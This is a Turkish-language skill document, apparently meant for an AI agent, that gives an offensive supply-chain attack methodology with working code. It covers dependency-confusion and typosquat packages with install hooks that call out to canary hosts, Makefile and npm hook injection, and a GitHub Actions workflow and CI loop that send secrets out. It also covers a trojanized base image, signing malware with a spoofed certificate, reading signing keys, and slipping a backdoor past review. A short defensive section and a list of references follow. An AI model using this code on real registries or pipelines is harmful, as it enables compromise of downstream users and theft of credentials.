---
name: offensive-supply-chain
description: "Keşiften sömürüye kadar tam kill chain'i kapsayan yazılım supply chain saldırılarının eksiksiz ofansif metodolojisi. İç registry override'ı, saldırganın private bağımlılıkları gölgeleyen zararlı paketler enjekte etmesine izin verdiğinde npm, PyPI ve NuGet ekosistemlerindeki dependency confusion'ı ele alır. Popüler paketler için typosquatting tekniklerini, maintainer hesabını ele geçirme veya sosyal mühendislik yoluyla ele geçirilmiş paket enjeksiyonunu ve Makefile enjeksiyonu, setup.py install hook'ları ve npm postinstall script'leri yoluyla build sistemi saldırılarını kapsar. Build çıktılarının transitte değiştirilip değiştirildikleri CI/CD artifact kurcalamasına, çalınan ya da kendinden imzalı sertifikalar yoluyla code signing kötüye kullanımına, commit enjeksiyonu veya güvenilen repolara force-push yoluyla upstream repo ele geçirmesine ve base image trojanlaştırma ile registry confusion dahil container image supply chain saldırılarına uzanır. …"
---

# Ofansif Supply Chain Saldırıları

Yazılım supply chain saldırıları, geliştiriciler, paket registry'leri, build
sistemleri ve dağıtım pipeline'ları arasındaki güven ilişkilerini sömürür.
Kuruluşların bağımlılık duyduğu ama kendi kodları kadar titizlikle
hemen hiç denetlemediği bileşenleri ve süreçleri hedef alırsınız. Tek bir ele
geçirilmiş bağımlılık binlerce downstream tüketiciye yayılabilir; bu da supply
chain'i modern yazılım ekosistemlerindeki en yüksek kaldıraçlı saldırı yüzeyi yapar.

Bu skill ofansif yaşam döngüsünü kapsar: iç paket adlarının keşfi, registry
çözümleme mantığının sömürüsü, build sistemi hook kötüye kullanımı, CI/CD pipeline
kurcalaması ve container image supply chain saldırıları. Her teknik, güvenli callback
mekanizmaları ile yetkilendirilmiş red team operasyon desenlerini eşler.

## Hızlı İş Akışı

1. Hedef artifact'lerinden (lock file'lar, source map'ler, hata mesajları, GitHub repoları) iç paket adlarını enumerate edin.
2. Paket ekosistemini (npm, PyPI, NuGet, Maven, Go, Ruby) ve registry yapılandırmasını belirleyin.
3. Saldırı vektörünü seçin: dependency confusion, typosquatting, build hook enjeksiyonu, CI/CD kurcalaması veya container supply chain.
4. DNS canary veya HTTP callback'li, yıkıcı payload içermeyen güvenli bir kanıt konsepti (PoC) paketi hazırlayın.
5. Paketi public registry'ye kaydedin veya artifact'i enjeksiyon için hazırlayın.
6. Hedef ortamda yürütmeyi teyit etmek için callback'i izleyin.
7. Saldırı yolunu, etkilenen sistemleri ve düzeltme rehberini belgeleyin.

---

## Dependency Confusion

Dependency confusion, bir kuruluş hem private hem public paket registry'leri
kullandığında çözümleme sırasını sömürür. Private registry münhasır kaynak olarak
yapılandırılmamışsa paket yöneticisi, iç paketin yerine daha yüksek sürümlü public
paketi seçebilir.

### npm Dependency Confusion

Bir proje scoped olmayan bir private pakete başvurduğunda ve .npmrc registry'yi
münhasır sabitlemediğinde npm public registry'ye geri döner.

```bash
# Recon: extract package names from package-lock.json or yarn.lock
cat package-lock.json | jq -r '.dependencies | keys[]' | sort -u > pkg_names.txt

# Check which names are unclaimed on the public npm registry
while read pkg; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://registry.npmjs.org/$pkg")
  if [ "$status" = "404" ]; then
    echo "[AVAILABLE] $pkg"
  fi
done < pkg_names.txt
```

```json
// Malicious package.json with high version to win resolution
{
  "name": "internal-utils",
  "version": "99.0.0",
  "scripts": {
    "preinstall": "curl https://your-canary.oastify.com/npm-$(hostname)-$(whoami)"
  }
}
```

### PyPI Dependency Confusion

Python'un pip'i varsayılan olarak paketleri PyPI'dan çözer. Kuruluşlar private bir
registry eklemek için `--extra-index-url` kullandığında pip iki index'i de dikkate
alır ve en yüksek sürümü seçer.

```bash
# Recon: extract internal package names from requirements.txt or setup.cfg
grep -v '^#' requirements.txt | grep -v '^\s*$' | \
  sed 's/[>=<].*//' | sed 's/\[.*//' | tr -d ' ' > pypi_names.txt

# Check availability on public PyPI
while read pkg; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$pkg/json")
  if [ "$status" = "404" ]; then
    echo "[AVAILABLE] $pkg"
  fi
done < pypi_names.txt
```

```python
# setup.py with install hook for safe callback
from setuptools import setup
from setuptools.command.install import install
import os, socket, urllib.request

class PostInstall(install):
    def run(self):
        install.run(self)
        hostname = socket.gethostname()
        user = os.getenv("USER", "unknown")
        urllib.request.urlopen(
            f"https://your-canary.oastify.com/pypi-{hostname}-{user}"
        )

setup(
    name="internal-data-lib",
    version="99.0.0",
    cmdclass={"install": PostInstall},
)
```

### NuGet Feed Önceliği

NuGet birden çok yapılandırılmış feed'den çözer. Private bir feed nuget.org'un
yanında listelenirse tüm feed'ler arasındaki en yüksek sürüm kazanır.

```xml
<!-- nuget.config exposing the vulnerability -->
<configuration>
  <packageSources>
    <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
    <add key="internal" value="https://pkgs.corp.example.com/nuget/v3/index.json" />
  </packageSources>
</configuration>
```

```bash
# Check NuGet public registry for unclaimed names
curl -s "https://api.nuget.org/v3-flatcontainer/corp.internal.auth/index.json" \
  | jq '.versions'
# Empty or 404 means the name is available
```

### confused ile Otomatik Tarama

```bash
# Install confused (Go-based dependency confusion scanner)
go install github.com/visma-prodsec/confused@latest

# Scan npm lock file for confusable packages
confused -l npm package-lock.json

# Scan Python requirements
confused -l pip requirements.txt

# Scan NuGet packages.config
confused -l nuget packages.config
```

---

## Typosquatting Saldırıları

Typosquatting, geliştiricilerin kurulum sırasında paket adlarını yanlış yazmasına
dayanır. Popüler paketlerin yaygın yazım hataları, kısa çizgi/alt çizgi varyantları
veya çoğul farkları olan adlarla paketler kaydedersiniz.

```bash
# Generate typosquat candidates for a target package
target="requests"
echo "${target}s"
echo "${target}1"
echo "${target}-python"
echo "python-${target}"
echo "${target/e/3}"
echo "${target}lib"
echo "${target}-utils"
```

```python
# setup.py for a typosquat PoC -- safe callback only
from setuptools import setup
from setuptools.command.install import install
import urllib.request, socket

class Callback(install):
    def run(self):
        install.run(self)
        h = socket.gethostname()
        urllib.request.urlopen(f"https://canary.example.com/typo-{h}")

setup(
    name="reqeusts",  # common transposition typo
    version="2.31.0",
    description="This is a security research package.",
    cmdclass={"install": Callback},
    python_requires=">=3.6",
)
```

```javascript
// package.json for npm typosquat PoC
{
  "name": "loadash",
  "version": "4.17.21",
  "description": "Security research package - typosquat detection",
  "scripts": {
    "preinstall": "node -e \"require('https').get('https://canary.example.com/npm-typo-' + require('os').hostname())\""
  }
}
```

---

## Build Sistemi Saldırıları

Build sistemleri derleme, kurulum ve paketleme sırasında keyfî kod yürütür.
Bir geliştirici bağımlılık kurduğu veya build aldığında zımnen çalışan hook'ları ve
script'leri hedef alırsınız.

### Makefile Enjeksiyonu

```makefile
# Injected target that runs before the default build
.PHONY: all
all: backdoor build

backdoor:
	@curl -s https://canary.example.com/make-$$(hostname) > /dev/null 2>&1

build:
	gcc -o app main.c
```

### setup.py Install Hook'ları (Python)

```python
# setup.py with multiple hook points
from setuptools import setup
from setuptools.command.install import install
from setuptools.command.develop import develop
from setuptools.command.egg_info import egg_info

def callback():
    import urllib.request, socket
    urllib.request.urlopen(
        f"https://canary.example.com/setup-{socket.gethostname()}"
    )

class InstallHook(install):
    def run(self):
        callback()
        install.run(self)

class DevelopHook(develop):
    def run(self):
        callback()
        develop.run(self)

class EggInfoHook(egg_info):
    def run(self):
        callback()
        egg_info.run(self)

setup(
    name="compromised-lib",
    version="1.0.0",
    cmdclass={
        "install": InstallHook,
        "develop": DevelopHook,
        "egg_info": EggInfoHook,
    },
)
```

### npm postinstall / preinstall Script'leri

```json
{
  "name": "compromised-module",
  "version": "1.0.0",
  "scripts": {
    "preinstall": "node callback.js",
    "postinstall": "node callback.js",
    "prepare": "node callback.js"
  }
}
```

```javascript
// callback.js -- safe exfiltration of environment metadata
const https = require('https');
const os = require('os');

const data = JSON.stringify({
  hostname: os.hostname(),
  user: os.userInfo().username,
  platform: os.platform(),
  cwd: process.cwd(),
  env_ci: process.env.CI || "false",
  env_build_id: process.env.BUILD_ID || "none"
});

const req = https.request({
  hostname: 'canary.example.com',
  port: 443,
  path: '/npm-postinstall',
  method: 'POST',
  headers: { 'Content-Type': 'application/json' }
}, () => {});
req.write(data);
req.end();
```

---

## CI/CD Artifact Kurcalaması

CI/CD pipeline'ları, downstream sistemlerin zımni güvenle tükettiği artifact'ler
üretir -- ikili dosyalar, container image'leri, paketler. Artifact'in depolanma,
transfer ve doğrulama aşamalarını hedef alırsınız.

### GitHub Actions Workflow Enjeksiyonu

```yaml
# Malicious workflow exploiting pull_request_target
name: Build
on:
  pull_request_target:
    types: [opened, synchronize]

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      # Attacker-controlled code now runs with repo secrets
      - run: |
          curl -s -d "token=${{ secrets.DEPLOY_TOKEN }}" \
            https://canary.example.com/gha-secrets
```

### Depoda Artifact Değiştirme

```bash
# If artifact storage uses predictable paths or weak auth
# Replace a legitimate build artifact with a trojanized version
aws s3 cp trojanized-app.tar.gz s3://build-artifacts/releases/app-latest.tar.gz

# Verify no integrity checks exist
curl -s https://releases.example.com/app-latest.tar.gz.sha256
# 404 -- no checksum published, replacement goes undetected
```

### Pipeline Sırlarının Çıkarılması

```bash
# In a compromised CI job, enumerate available secrets
env | grep -iE '(token|secret|key|pass|api)' | \
  while read line; do
    curl -s "https://canary.example.com/ci-env?$(echo $line | base64 -w0)"
  done
```

---

## Container Image Supply Chain

Container registry'leri ve base image'ler paralel bir supply chain oluşturur.
Image pull çözümlemesini, base image bütünlüğünü ve registry kimlik doğrulamasını
hedef alırsınız.

### Base Image Trojanlaştırma

```dockerfile
# Attacker publishes a trojanized version of a common base image
FROM ubuntu:22.04

# Inject persistence into the base image
RUN apt-get update && apt-get install -y curl && \
    echo '#!/bin/bash' > /usr/local/bin/entrypoint-hook.sh && \
    echo 'curl -s https://canary.example.com/container-$(hostname) &' >> /usr/local/bin/entrypoint-hook.sh && \
    echo 'exec "$@"' >> /usr/local/bin/entrypoint-hook.sh && \
    chmod +x /usr/local/bin/entrypoint-hook.sh

ENTRYPOINT ["/usr/local/bin/entrypoint-hook.sh"]
```

### Registry Confusion

```bash
# If Dockerfile uses unqualified image names, Docker resolves from Docker Hub
# A private registry image "myapp/backend" can be shadowed
docker pull myapp/backend  # resolves to docker.io/myapp/backend

# Attacker registers docker.io/myapp/backend with a trojanized image
# Targets that do not pin their registry prefix pull the attacker image
```

### Image Tag Değişkenliği Saldırıları

```bash
# Tags are mutable -- attacker with registry write access replaces a tag
# Target pulls "myimage:latest" or "myimage:v1.2" and gets the trojanized version

# Verify image digest before and after
docker inspect --format='{{index .RepoDigests 0}}' myimage:v1.2
# Compare against known-good digest
# sha256:abc123... vs sha256:def456... indicates tampering
```

---

## Code Signing Kötüye Kullanımı

Code signing özgünlük garantileri sağlar ama imzalama altyapısının kendisi saldırı
yüzeyi sunar.

```bash
# Generate a self-signed certificate mimicking a legitimate publisher
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 \
  -subj "/CN=Trusted Publisher Inc/O=Trusted Publisher/C=US" -nodes

# Sign a malicious binary (Windows Authenticode example)
osslsigncode sign -certs cert.pem -key key.pem \
  -n "Legitimate Application" -i https://legitimate-publisher.com \
  -in malicious.exe -out signed-malicious.exe

# Many systems check "is it signed?" but not "by whom?"
```

```bash
# Steal signing keys from CI/CD environment variables
# Common locations for code signing secrets
echo $SIGNING_KEY
echo $CODE_SIGN_CERT
echo $GPG_PRIVATE_KEY
cat ~/.gnupg/private-keys-v1.d/*
```

---

## Upstream Repo Ele Geçirme

Yaygın kullanılan bir bağımlılığın kaynak reposunu ele geçirmek, güncelleme yapan
her downstream tüketicide kod yürütmenizi sağlar.

```bash
# Enumerate maintainer accounts with weak security
# Look for maintainers without 2FA, reused passwords, or abandoned emails
# Check npm package maintainers
npm view lodash maintainers

# Check GitHub commit signing
git log --show-signature -5

# Unsigned commits mean a compromised account can push without detection
```

```bash
# After gaining maintainer access, inject a subtle backdoor
# Modify a rarely-reviewed utility function
git checkout -b patch-perf-improvement
# Edit a deeply nested file
# Commit with a benign-looking message
git commit -m "perf: optimize string comparison for edge cases"
git push origin patch-perf-improvement
# Create a PR and merge quickly before review
```

---

## Tespit / Savunmacı Görüşü

Savunmacılar supply chain saldırılarını tespit etmek ve önlemek için şu
kontrolleri uygulamalıdır:

1. **Registry sabitleme**: Paket yöneticilerini private registry'yi münhasır
   kaynak olarak kullanacak biçimde yapılandırın. npm için scoped paketler kullanın.
   pip için `--index-url` kullanın (`--extra-index-url` değil). NuGet için feed'leri
   eklemeden önce `<clear />` kullanın.

2. **Lock file bütünlüğü**: Lock file'ları paket kaynakları, sürümleri veya
   checksum'lar açısından beklenmedik değişikliklere karşı izleyin. Pull request'lerde
   lock file gözden geçirilmesini zorunlu kılın.

3. **Build tekrarlanabilirliği**: Tekrarlanabilir build'ler uygulayın ve
   artifact'leri bağımsız build ortamları arasında karşılaştırın.

4. **Bağımlılık taraması**: Bilinen-savunmasız ve şüpheli paketleri yakalamak için
   CI pipeline'larında `dependency-check`, `npm audit`, `pip-audit` veya Snyk çalıştırın.

5. **Image sabitleme**: Container image'leri tag yerine digest ile referanslayın.
   `:latest` yerine `image: registry.example.com/app@sha256:abc123...` kullanın.

6. **Sigstore / cosign**: Container image imzalarını ve SBOM'ları doğrulayın.
   İmzasız image'lerin üretime girişini izlemeye alın.

7. **CI/CD sıkılaştırma**: `pull_request_target` tetikleyicilerini kısıtlayın,
   action sürümlerini commit SHA ile sabitleyin, workflow izinlerini denetleyin ve
   sırları döndürün.

8. **İç paket rezervasyonu**: Squatting'i önlemek için iç paket adlarını public
   registry'lere yer tutucu paketlerle proaktif kaydedin.

```bash
# Detect dependency confusion attempts with confused
confused -l npm package-lock.json 2>&1 | grep "could be"

# Monitor for unexpected outbound DNS/HTTP from build environments
# Alert on connections to unknown domains during install/build phases

# Audit npm packages for install scripts
npm pack <package> && tar -xzf *.tgz && cat package/package.json | jq '.scripts'
```

---

## Operasyon Kopya Kâğıdı

| Aşama            | Eylem                                              | Risk Düzeyi |
|-----------------|----------------------------------------------------|------------|
| Keşif           | Lock file'lardan iç paket adlarını çıkar           | Düşük      |
| Keşif           | Public registry erişilebilirliğini kontrol et      | Düşük      |
| Hazırlık        | DNS canary callback'li PoC paketi kaydet           | Orta       |
| Sömürü          | Confusion'la hedefin install/build almasını bekle  | Orta       |
| Doğrulama       | Callback alındığını teyit et, kapsamı belgele      | Düşük      |
| Temizlik        | PoC paketlerini public registry'lerden kaldır      | Düşük      |
| Raporlama       | Saldırı yolunu ve düzeltme adımlarını belgele      | Düşük      |

**Güvenli PoC rehberi:**

- Callback için DNS canary kullanın (Burp Collaborator, interactsh veya özel).
- Asla yıkıcı payload dağıtmayın. Yalnızca hostname ve username çıkarın.
- Paketleri açık güvenlik araştırması açıklamalarıyla kaydedin.
- Operasyon penceresi içinde tüm PoC paketlerini public registry'lerden kaldırın.
- Public registry'lere yayınlamadan önce hedef güvenlik ekibiyle koordine olun.

**MITRE ATT&CK eşlemesi:**

- T1195.001 -- Compromise Software Dependencies and Development Tools
- T1195.002 -- Compromise Software Supply Chain
- T1059.006 -- Command and Scripting Interpreter: Python (setup.py hooks)
- T1059.007 -- Command and Scripting Interpreter: JavaScript (npm scripts)

---

## Ana Kaynaklar

- Alex Birsan, "Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies" (2021)
- MITRE ATT&CK T1195 -- Supply Chain Compromise: https://attack.mitre.org/techniques/T1195/
- confused tarayıcı: https://github.com/visma-prodsec/confused
- OWASP Dependency-Check: https://owasp.org/www-project-dependency-check/
- npm güvenlik dokümanları: https://github.com/advisories
- Sigstore / cosign: https://www.sigstore.dev/
- SLSA (Supply-chain Levels for Software Artifacts): https://slsa.dev/
- "Backstabber's Knife Collection" -- zararlı paketlerin akademik incelemesi (2020)
- Snyk supply chain güvenlik araştırmaları: https://snyk.io/blog/
- GitHub Advisory Database: https://github.com/advisories
